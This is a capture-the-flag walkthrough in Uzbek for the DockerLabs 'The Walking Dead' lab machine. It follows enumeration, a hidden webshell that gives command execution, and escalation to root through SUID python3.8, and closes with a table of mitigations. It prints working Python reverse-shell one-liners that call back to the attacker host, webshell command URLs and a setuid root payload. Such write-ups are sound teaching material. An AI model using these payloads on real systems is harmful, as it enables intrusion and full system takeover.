# 🧟 The Walking Dead — CTF | DockerLabs

> _"Survive... if you can."_

[DockerLabs](https://dockerlabs.es/) platformasidagi zaif **The Walking Dead** mashinasi uchun writeup. Dastlabki rekognossirovkadan **root** huquqini qo'lga kiritishgacha bo'lgan to'liq yo'l.

|  |  |
|---|---|
| **Platforma** | DockerLabs |
| **Qiyinlik** | Oson |
| **Texnikalar** | Veb-enumeratsiya · Manba kodidagi yashirin havola · Webshell / RCE · Reverse shell · SUID privesc |
| **Nishon IP** | `172.17.0.2` |
| **Hujumchi IP** | `172.17.0.1` |

* * *

## 📑 Mundarija

1. [Rekognossirovka](#-1-rekognossirovka)
2. [Veb-enumeratsiya](#-2-veb-enumeratsiya)
3. [Ekspluatatsiya — Yashirin webshell](#-3-ekspluatatsiya--yashirin-webshell)
4. [Interaktiv shell (www-data)](#-4-interaktiv-shell-www-data)
5. [Imtiyozlarni oshirish — SUID python3.8](#-5-imtiyozlarni-oshirish--suid-python38)
6. [Hujum zanjiri](#-hujum-zanjiri)
7. [Himoya choralari](#-himoya-choralari)
8. [Manbalar](#-manbalar)

* * *

## 🔍 1. Rekognossirovka

Nishonni xizmatlar bo'yicha skanerlashdan boshlaymiz.

```bash
nmap -sV -sC 172.17.0.2
```

![nmap skanerlash](assets/01-nmap.png)

Ikkita port ochiq:

- **22/tcp** — OpenSSH 8.2p1 (Ubuntu)
- **80/tcp** — Apache 2.4.41, sahifa sarlavhasi `The Walking Dead - CTF`

Hozircha SSH parollari yo'q, shuning uchun kirish yo'li — veb-server.

* * *

## 🌐 2. Veb-enumeratsiya

Veb-ildizni kataloglar va fayllar uchun fuzzing qilamiz.

```bash
ffuf -u http://172.17.0.2/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

![ffuf katalog fuzzing](assets/02-ffuf-dirs.png)

Bu `hidden` katalogi va `server-status` ni topadi. Ammo asl kirish nuqtasi ko'z oldida yashiringan.

### 🕵 Kalit: sahifa manba kodi

Asosiy sahifani (ya'ni *"Survive... if you can."* ekranini) ochib, HTML kodini ko'rib chiqsak, sahifa ko'rinmaydigan tarzda ko'rsatmagan havolani topamiz:

```html
<p class="hidden-link"><a href="hidden/.shell.php">Access Panel</a></p>
```

![manba kodidagi yashirin havola](assets/03-source-shell-link.png)

`hidden/` ichidagi `.shell.php` nuqta bilan boshlanuvchi fayl — to'g'ridan-to'g'ri manba kodida ko'rsatilgan, shuning uchun uni faqat katalog fuzzing bilan topib bo'lmaydi.

* * *

## 💥 3. Ekspluatatsiya — Yashirin webshell

`.shell.php` `cmd` parametrini qabul qiladi va uni serverda bajaradi. Masofaviy kod bajarishni (RCE) tasdiqlaymiz:

```
http://172.17.0.2/hidden/.shell.php?cmd=id
```

![www-data sifatida RCE](assets/04-rce-id.png)

`uid=33(www-data)` — RCE tasdiqlandi. Uy katalogiga tezda nazar tashlaymiz:

```
http://172.17.0.2/hidden/.shell.php?cmd=ls /home/www-data
```

![www-data uy katalogi](assets/05-ls-hijack.png)

### Reverse shell tayyorlash

Webshell noqulay, shuning uchun to'liq reverse shell olamiz. Bash `/dev/tcp` bir qatorligi ishlamadi, lekin mashinada Python mavjud:

```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("172.17.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
```

![reverse shell payloadlar](assets/06-revshell-payloads.png)

### Tinglash va payloadni jo'natish

Listener ishga tushiramiz, so'ng Python payloadni `.shell.php?cmd=...` orqali jo'natamiz:

```bash
nc -lvnp 4444
```

![reverse shellni jo'natish](assets/07-revshell-fire.png)

* * *

## 🐚 4. Interaktiv shell (www-data)

Listener ulanishni qabul qiladi. TTY ni barqarorlashtiramiz:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z, so'ng:
stty raw -echo; fg
# so'ng:
export TERM=xterm
```

![www-data shell qo'lga kiritildi](assets/08-shell-caught.png)

Endi biz **`www-data`** sifatida tizimdamiz.

* * *

## 👑 5. Imtiyozlarni oshirish — SUID python3.8

SUID binarylarni qidiramiz.

```bash
find / -perm -4000 2>/dev/null
```

![SUID qidiruv](assets/09-suid-find.png)

Hammasi standart Debian binarylari, **`/usr/bin/python3.8` dan tashqari** — unda SUID biti o'rnatilgan, aynan shu bizning vektorimiz. ([GTFOBins: SUID python](https://gtfobins.github.io/gtfobins/python/#suid))

### 🪤 Chalg'ituvchi tuzoq (red herring)

Undan foydalanishdan oldin ochiq-oydin tuzoqni chetga suramiz. Uy katalogida `hijack.py` bor, u shunchaki `/usr/local/bin/wwwdata_vuln` ni ishga tushiradi va keyin bash ochadi:

![hijack.py chalg'ituvchi tuzoq](assets/10-hijack-redherring.png)

`wwwdata_vuln` **SUID emas** — u root egaligida, lekin kim ishga tushirsa, o'sha huquqda ishlaydi, demak shunchaki yana bitta www-data shell beradi. Qo'rqinchli nomi va root egaligidagi fayl — bu tuzoq. Bu yo'ldan voz kechamiz.

> ⚠ **Muhim tafsilot:** SUID Python sizga *effective* root beradi, lekin ochilgan shell, agar avval `os.setuid(0)` bilan huquqni qaytarib olmasangiz, imtiyozni real UID ga tushirib yuboradi. Uni o'tkazib yuborsangiz, yana `www-data` ga qaytasiz.

### Root olish

Payloadni root reverse shell sifatida tuzamiz (toza TTY uchun `socat` listenerga yuboramiz). Binary albatta `/usr/bin/python3.8` bo'lishi va payload albatta `os.setuid(0)` ni o'z ichiga olishi shart:

```python
/usr/bin/python3.8 -c 'import sys,socket,os,pty;os.setuid(0);s=socket.socket();s.connect(("172.17.0.1",12345));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
```

```bash
# listener (toza TTY)
socat file:/dev/tty,raw,echo=0 tcp-listen:12345
```

![SUID python orqali root shell](assets/13-root.png)

```
# whoami
root
```

🎉 **Biz root bo'ldik!** Mashina egallab olindi.

* * *

## 🧩 Hujum zanjiri

```
Veb-enum  ──►  hidden/.shell.php (manba)  ──►  ?cmd= RCE (www-data)
                                                     │
                                                     ▼
                           Python reverse shell  ──►  www-data TTY
                                                     │
                                                     ▼
                       SUID python3.8 + os.setuid(0)  ──►  🏁 ROOT
```

* * *

## 🛡 Himoya choralari

| Kamchilik | Tavsiya |
|---|---|
| Serverda qoldirilgan webshell (`.shell.php`) | Debug/exec endpointlarni hech qachon productionga chiqarmang; backdoorlarni olib tashlang |
| Manba kodida ochiq qolgan maxfiy havola | Kirish nazorati uchun "yashirin" HTML havolalarga tayanmang (security through obscurity) |
| `cmd` to'g'ridan-to'g'ri shellga uzatilishi | Foydalanuvchi kiritmasini hech qachon shellga bermang; validatsiya qiling va `system()` kabi chaqiruvlardan voz keching |
| Python interpretatoridagi SUID biti | Interpretator/shelllarga SUID qo'ymang; SUID binarylarni muntazam tekshiring |
| Haddan ortiq imtiyozli `www-data` | Eng kam imtiyoz tamoyilini qo'llang; veb-foydalanuvchi escalation yo'liga yetib bormasligi kerak |

* * *

## 📚 Manbalar

- [GTFOBins — python (SUID)](https://gtfobins.github.io/gtfobins/python/#suid)
- [DockerLabs](https://dockerlabs.es/)
